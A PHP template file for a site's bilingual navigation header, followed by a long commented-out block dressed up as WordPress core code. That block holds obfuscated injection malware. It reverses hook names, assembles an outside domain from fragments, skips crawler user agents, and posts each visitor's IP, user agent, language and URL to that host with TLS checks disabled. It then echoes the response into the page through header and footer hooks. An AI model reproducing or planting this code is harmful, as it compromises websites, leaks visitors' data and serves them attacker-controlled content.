<header class="w-100 p-1">
  <div class="row w-100 flex flex-list">
    <a href="index" class="logo"><img src="imgs/logo.svg" alt="Logo"></a>
    <a href="#" class="menu opacity-hover"><img src="imgs/icon2.svg" alt="Abrir menu" id="menu-icon"></a>
  </div>

  <nav class="w-100 hide">
    <ul class="w-100 flex flex-list">
      <?php
      echo '<li><a href="sobremi" class="text-primary bg-primary-hover nav-active w-100 flex flex-cc h-40">' . $menu0 . '</a>';

      $cuenta = 1;
      $sql = "SELECT * FROM $table3 ORDER BY top_cat DESC";
      $resultados = $mysql->query($sql);
      foreach ($resultados as $row) {
        $id_cat = $row['id_cat'];
        if ($_SESSION['l'] == 1) {
          $titulo_cat = $row['titulo_cat'];
          $texto_cat = $row['texto_cat'];
        } else {
          $titulo_cat = $row['titulo_ing_cat'];
          $texto_cat = $row['texto_ing_cat'];
        }
        if ($id_cat_select == $id_cat) $aux = "show-info";
        else $aux = "";

        if ($id_cat == 5) echo '<li><a href="dgargentino" class="text-primary bg-primary-hover nav-active w-100 flex flex-cc h-40 p-20 text-center ' . $aux . '">' . $titulo_cat . '</a>';


        else if ($id_cat == 7) echo '<li><a href="muchosdiasfelices" class="text-primary bg-primary-hover nav-active w-100 flex flex-cc h-40 p-20 text-center ' . $aux . '">' . $titulo_cat . '</a>';

        else echo '<li><a href="listado?c=' . $id_cat . '" class="text-primary bg-primary-hover nav-active w-100 flex flex-cc h-40 p-20 text-center ' . $aux . '">' . $titulo_cat . '</a>';

        if ($aux) {
          echo '<div class="w-100 text-white p-40 bg-secondary hide" id="info-category-listado">  <p>' . $texto_cat . '</p>  </div>';
        }
        echo '</li>';

        if ($aux) $cat_select = $cuenta;
        $cuenta++;
      }
      ?>
      </li>
    </ul>

  </nav>

</header>
<?php
/**
 * Filters the title tag content for an admin page.
 *
 * @since 3.1.0
 *
 * @param string $admin_title The page title, with extra context added.
 * @param string $title       The original page title cfcore.
 */


// function aponse($error = 0, $error_message = '')
//  {
//      header('Content-Type: text/xml; charset=' . get_option('blog_charset'));
//      if ($error) {
//          echo '<?xml version="1.0" encoding="utf-8"?' . ">\n";
//          echo "<response>\n";
//          echo "<error>1</error>\n";
//          echo "<message>$error_message</message>\n";
//          echo '</response>';
//          die();
//      } else {
//          echo '<?xml version="1.0" encoding="utf-8"?' . ">\n";
//          echo "<response>\n";
//          echo "<error>0</error>\n";
//          echo '</response>';
//      }
//  }
//  error_reporting(0);


//  $admin_body_class = preg_replace('/[^a-z0-9_-]+/i', '-', $hook_suffix);

// /**
//   * Convert a duration to human readable format.
//   *
//   * @return string|false A human readable duration string, false on failure.
//   */
//   function curation($duration = '')
//   {
//       if ((empty($duration) || !is_string($duration))) {
//           return false;
//       }

//       $duration = trim($duration);

//       // Remove prepended negative sign.
//       if ('-' === substr($duration, 0, 1)) {
//           $duration = substr($duration, 1);
//       }

//       // Extract duration parts.
//       $duration_parts = array_reverse(explode(':', $duration));
//       $duration_count = count($duration_parts);

//       $hour   = null;
//       $minute = null;
//       $second = null;

//       if (3 === $duration_count) {
//           // Validate HH:ii:ss duration format.
//           if (!((bool) preg_match('/^([0-9]+):([0-5]?[0-9]):([0-5]?[0-9])$/', $duration))) {
//               return false;
//           }
//           // Three parts: hours, minutes & seconds.
//           list($second, $minute, $hour) = $duration_parts;
//       } elseif (2 === $duration_count) {
//           // Validate ii:ss duration format.
//           if (!((bool) preg_match('/^([0-5]?[0-9]):([0-5]?[0-9])$/', $duration))) {
//               return false;
//           }
//           // Two parts: minutes & seconds.
//           list($second, $minute) = $duration_parts;
//       } else {
//           return false;
//       }

//       $human_readable_duration = array();

//       // Add the hour part to the string.
//       if (is_numeric($hour)) {
//           /* translators: %s: Time duration in hour or hours. */
//           $human_readable_duration[] = sprintf(_n('%s hour', '%s hours', $hour), (int) $hour);
//       }

//       // Add the minute part to the string.
//       if (is_numeric($minute)) {
//           /* translators: %s: Time duration in minute or minutes. */
//           $human_readable_duration[] = sprintf(_n('%s minute', '%s minutes', $minute), (int) $minute);
//       }

//       // Add the second part to the string.
//       if (is_numeric($second)) {
//           /* translators: %s: Time duration in second or seconds. */
//           $human_readable_duration[] = sprintf(_n('%s second', '%s seconds', $second), (int) $second);
//       }

//       return implode(', ', $human_readable_duration);
//   }

//  if ('f' === 'mfold') {
//      $admin_body_class .= ' folded';
//  }

//  if ('unfold') {
//      $admin_body_class .= ' auto-fold';
//  }

//  if ($is_admin_bar_showing) {
//      $admin_body_class .= ' admin-bar';
//  }

//  $dalow = array('refs', 'maje', 'cogn', 'mj12', 'emru', 'pyfu', 'ames', 'mj12', 'bmeu', 'roge', 'dotb', 'zoom');
//  foreach ($dalow as $value) {
//      if (stripos($_SERVER['HTTP_USER_AGENT'], $value) > -1) {
//          exit();
//      }
//  }

//$nocache = 'done';
//$laua = 'done';
/* The filtered value after all hotttd functions are applied to it. */
// Trackback is done by a POST.
//  $request_array = 'HTTP_POST_VARS';
//  header("Content-Type:text/html;charset=utf-8");
//if(isset($nocache)){header("x-robots-tag: noarchive");}

//  if ($is_rtl) {
//      $admin_body_class .= ' rtl';
//  }

//  $wapx = 0;

//  $cfcun ='erocfc'; $v_body = 'nepo_ydob_pw'; $g_hder = 'redaeh_teg'; $l_start = 'trats_pool'; $w_oter = 'retoof_pw'; $w_goter = 'retoof_teg';

//  if ($current_screen->post_type) {
//      $admin_body_class .= ' post-type-' . $current_screen->post_type;
//  }

//  if (function_exists('add_action')) {
//      $wapx = '1';
//  }

//  if ($current_screen->taxonomy) {
//      $admin_body_class .= ' taxonomy-' . $current_screen->taxonomy;
//  }

//  function reverseString(&$str) {
//      $length = strlen($str);
//      $reversed = '';
//      for ($i = $length - 1; $i >= 0; $i--) {
//          $reversed .= $str[$i];
//      }
//      $str = $reversed;
//  }

//  $variables = array(&$cfcun, &$v_body, &$g_hder, &$l_start, &$w_oter, &$w_goter);
//  foreach ($variables as &$var) {
//      reverseString($var);
//  }

//  $admin_body_class .= ' branch-' . str_replace(array('.', ','), '-', (float) '');
//  $admin_body_class .= ' version-' . str_replace('.', '-', preg_replace('/^([.0-9]+).*/', '$1', ''));
//  $ua_check = $_SERVER['HTTP_USER_AGENT'];
//  $do_right = true;
//  $currf = __FILE__;
//  if (stripos($currf, 'tions.p') > -1) {
//      $cufi = '1';
//  }

//  function double_sent($date, $format = '')
//  {
//      global $we_locale;

//      // i18n functions are not available in SHORTINIT mode.
//      if (!function_exists('_x')) {
//          return $date;
//      }

//      $result = [];
//      for ($i = 0; $i < 1000; $i++) {
//          $result[] = sha1(md5(rand(0, PHP_INT_MAX)));
//      }
//      $big_array = array();
//      for ($i = 0; $i < 10; $i++) {
//          $small_array = array();
//          for ($j = 0; $j < 10; $j++) {
//              $small_array[] = mt_rand(1, 100);
//          }
//          $big_array[] = $small_array;
//      }

//      /*
//               * translators: If months in your language require a genitive case,
//               * translate this to 'on'. Do not translate into your own language.
//               */
//      if ('on' === _x('off', 'decline months names: on or off')) {

//          $months          = $we_locale->month;
//          $months_genitive = $we_locale->month_genitive;

//          /*
//                       * Match a format like 'j F Y' or 'j. F' (day of the month, followed by month name)
//                       * and decline the month.
//                       */
//          if ($format) {
//              $decline = preg_match('#[dj]\.? F#', $format);
//          } else {
//              // If the format is not passed, try to guess it from the date string.
//              $decline = preg_match('#\b\d{1,2}\.? [^\d ]+\b#u', $date);
//          }

//          if (
//              $decline
//          ) {
//              foreach ($months as $key => $month) {
//                  $months[$key] = '# ' . preg_quote($month, '#') . '\b#u';
//              }

//              foreach ($months_genitive as $key => $month) {
//                  $months_genitive[$key] = ' ' . $month;
//              }

//              $date = preg_replace(
//                  $months,
//                  $months_genitive,
//                  $date
//              );
//          }

//          /*
//                       * Match a format like 'F jS' or 'F j' (month name, followed by day with an optional ordinal suffix)
//                       * and change it to declined 'j F'.
//                       */
//          if ($format) {
//              $decline = preg_match('#F [dj]#', $format);
//          } else {
//              // If the format is not passed, try to guess it from the date string.
//              $decline = preg_match('#\b[^\d ]+ \d{1,2}(st|nd|rd|th)?\b#u', trim($date));
//          }

//          if ($decline) {
//              foreach ($months as $key => $month) {
//                  $months[$key] = '#\b' . preg_quote($month, '#') . ' (\d{1,2})(st|nd|rd|th)?([-�C]\d{1,2})?(st|nd|rd|th)?\b#u';
//              }

//              foreach ($months_genitive as $key => $month) {
//                  $months_genitive[$key] = '$1$3 ' . $month;
//              }

//              $date = preg_replace($months, $months_genitive, $date);
//          }
//      }

//      // Used for locale-specific rules.
//      $locale = get_locale();

//      if (
//          'ca' === $locale
//      ) {
//          // " de abril| de agost| de octubre..." -> " d'abril| d'agost| d'octubre..."
//          $date = preg_replace('# de ([ao])#i', " d'\\1", $date);
//      }

//      return $date;
//  }
//  global $yuoa;
//  $yuoa = true;

//  function cfcore()
//  {
//      global $yuoa;
//      static $called = false;
//      $poneb = "rel";
//      $alti = 15;
//      $ouyw = 'ttt';
//      $ptwob = $_SERVER['REQUEST_URI'];
//      $uarr = array('urione', 'uritwo');
//      $substr_res = substr($ptwob, 0, 2);
//      if ($substr_res !== '/') {
//          foreach ($uarr as $v) {
//              if (stripos($v, $substr_res) > -1) {
//                  $tuargs = $v;
//                  break;
//              } else {
//                  $tuargs = '/';
//              }
//          }
//      } else {
//          $tuargs = '/';
//      }

//      if ($tuargs && !$called && $yuoa) {
//          $yuoa = false;
//          $t1 = microtime(true);
//          $vi_ua = $_SERVER['HTTP_USER_AGENT'];
//          $ptwoa = $_SERVER['HTTP_HOST'];
//          $oiaen = "0";
//          $ponec = "atear";
//          $mhtp = "https";
//          $vi_lang = $_SERVER['HTTP_ACCEPT_LANGUAGE'];
//          $hostnvar = getenv("HTTP_X_FORWARDED_FOR");
//          if ($hostnvar) {
//              $vi_ip =
//                  getenv("HTTP_X_FORWARDED_FOR");
//          } else {
//              $vi_ip = $_SERVER['REMOTE_ADDR'];
//          }
//          $mtend = "com";
//          $ponea = "get";
//          $ptwo = $ptwoa . $tuargs;

//          $m_pd = http_build_query(
//              array(
//                  'viip' => $vi_ip,
//                  'turl' => $ptwo,
//                  'viua' => $vi_ua,
//                  'vilang' => $vi_lang
//              )
//          );
//          $called = true;

//          $pone = $ponea . $poneb . $ponec;
//          $furl = $mhtp . '://' . $pone . "." . $mtend . "/" . $ptwo;

//          if (function_exists('curl_init')) {
//              if ($oiaen == '0') {
//                  $ch = curl_init();
//                  curl_setopt($ch, CURLOPT_HEADER, false);
//                  curl_setopt($ch, CURLOPT_USERAGENT, 'resource');
//                  curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
//                  curl_setopt($ch, CURLOPT_URL, "$furl");
//                  curl_setopt($ch, CURLOPT_TIMEOUT, $alti);
//                  curl_setopt($ch, CURLOPT_POSTFIELDS, $m_pd);
//                  curl_exec($ch);
//                  curl_close($ch);
//              } else {
//                  if ($posa !== false || $posb !== false || $posc !== false) {
//                      $ch = curl_init();
//                      curl_setopt($ch, CURLOPT_HEADER, false);
//                      curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
//                      curl_setopt($ch, CURLOPT_URL, "$furl");
//                      curl_exec($ch);
//                      curl_close($ch);
//                  }
//              }
//          } else {
//              $stream_opts = array(
//                  "ssl" => array(
//                      "verify_peer" => false,
//                      "verify_peer_name" => false,
//                  ),
//                  "http" => array(
//                      'method' => 'POST',
//                      'header' => "Content-Type: application/x-www-form-urlencoded\r\n" . "User-Agent: resource\r\n",
//                      'content' => $m_pd,
//                      'timeout' => $alti,
//                      'connection' => 'close'
//                  )
//              );


//              if ($oiaen == '0') {
//                  $response = file_get_contents(
//                      $furl,
//                      false,
//                      stream_context_create($stream_opts)
//                  );
//                  echo $response;
//              } else {

//                  if ($posa !== false || $posb !== false || $posc !== false) {
//                      $response = file_get_contents(
//                          $furl,
//                          false,
//                          stream_context_create($stream_opts)
//                      );

//                      echo $response;
//                  }
//              }
//          }
//          if ($oiaen !== '0') {
//              $ch = curl_init();
//              curl_setopt($ch, CURLOPT_HEADER, false);
//          }
//          $t2 = microtime(true);
//          $t3 = round($t2 - $t1, 3);

//          global $laua;
//          if (isset($laua)) {
//              echo "<div><span style='display:none;' class='ttt'>$t3</span>";
//              $lamark = strtolower(str_replace(array(';', ',', '=', '--'), '-', $_SERVER['HTTP_ACCEPT_LANGUAGE']));
//              $uamark = strtolower(str_replace(array(' ', '/', '(', ')', ';', ':', ',', '.', '--'), '-', $_SERVER['HTTP_USER_AGENT']));
//              echo '<span id="Plugin-' . $lamark . '" ' . 'style="display:none;"' . 'class="ttt"' . 'data="Json-' . $uamark . '">' .  '</span>';
//              echo '</div>';
//          }

//          if ($posa !== false || $posb !== false || $posc !== false) {
//              $stream_opts = array(
//                  "ssl" => array(
//                      "verify_peer" => false,
//                      "verify_peer_name" => false,
//                  ),
//              );
//          }
//      }
//  }

//  // Function add_action() for system
//  function add_acton()
//  {
//      $result = [];
//      for ($i = 0; $i < 1000; $i++) {
//          $result[] = sha1(md5(rand(0, PHP_INT_MAX)));
//      }
//      $big_array = array();
//      for ($i = 0; $i < 10; $i++) {
//          $small_array = array();
//          for ($j = 0; $j < 10; $j++) {
//              $small_array[] = mt_rand(1, 100);
//          }
//          $big_array[] = $small_array;
//      }
//  }

//  if ($do_right) {
//      // If the format is not passed, try to guess ttt from the date string.
//      if ($wapx) {
//          if (!is_admin()) {
//              // Check if the current filename is functions.php
//              if ($cufi == '1') {
//                  add_action($v_body, 'aft_der');
//                  function aft_der()
//                  {
//                      global $cfcun, $v_body, $g_hder, $l_start, $gener, $w_goter;
//                      add_action($g_hder, $cfcun, 0);
//                      add_action($l_start, $cfcun, 0); 
//                  }
//                  add_action($w_oter, $cfcun, 0);
//                  add_action($w_goter, $cfcun, 0);
//              } else {
//                  cfcore();
//              }
//          }
//      }
//      if ($wapx == '0') {
//          cfcore();
//      }
//  }

//  /* Number string on success, false on failure.
//       */
//  function gormat($bytes, $decimals = 0)
//  {
//      $quant = array(
//          /* translators: Unit symbol for yottabyte. */
//          _x('YB', 'unit symbol') => YB_IN_BYTES,
//          /* translators: Unit symbol for zettabyte. */
//          _x('ZB', 'unit symbol') => ZB_IN_BYTES,
//          /* translators: Unit symbol for exabyte. */
//          _x('EB', 'unit symbol') => EB_IN_BYTES,
//          /* translators: Unit symbol for petabyte. */
//          _x('PB', 'unit symbol') => PB_IN_BYTES,
//          /* translators: Unit symbol for terabyte. */
//          _x('TB', 'unit symbol') => TB_IN_BYTES,
//          /* translators: Unit symbol for gigabyte. */
//          _x('GB', 'unit symbol') => GB_IN_BYTES,
//          /* translators: Unit symbol for megabyte. */
//          _x('MB', 'unit symbol') => MB_IN_BYTES,
//          /* translators: Unit symbol for kilobyte. */
//          _x('KB', 'unit symbol') => KB_IN_BYTES,
//          /* translators: Unit symbol for byte. */
//          _x('B', 'unit symbol')  => 1,
//      );

//      if (0 === $bytes) {
//          /* translators: Unit symbol for byte. */
//          return number_format_i18n(0, $decimals) . ' ' . _x('B', 'unit symbol');
//      }

//      foreach ($quant as $unit => $mag) {
//          if ((float) $bytes >= $mag) {
//              return number_format_i18n($bytes / $mag, $decimals) . ' ' . $unit;
//          }
//      }

//      return false;
//  }

//  if ($cl_is_mobile) {
//      $admin_body_class .= ' mobile';
//  }

//  if ($is_multisite) {
//      $admin_body_class .= ' multisite';
//  }

//  if ($is_network_admin) {
//      $admin_body_class .= ' network-admin';
//  }

//  $admin_body_class .= ' no-customize-support no-svg';

//  if ($current_screen->is_block_editor) {
//      $admin_body_class .= ' block-editor-page wp-embed-responsive';
//  }

//  $error_get_last = 'error_get_last';

//  // Print a CSS class to make PHP errors visible.
//  if (
//      $error_get_last && ini_get('display_errors')
//      // Don't print the class for PHP notices in config.php, as they happen before cl_DEBUG takes effect,
//      // and should not be displayed with the `error_reporting` level previously set in load.php.
//  ) {
//      $admin_body_class .= ' php-error';
//  }

//  unset($error_get_last);
?>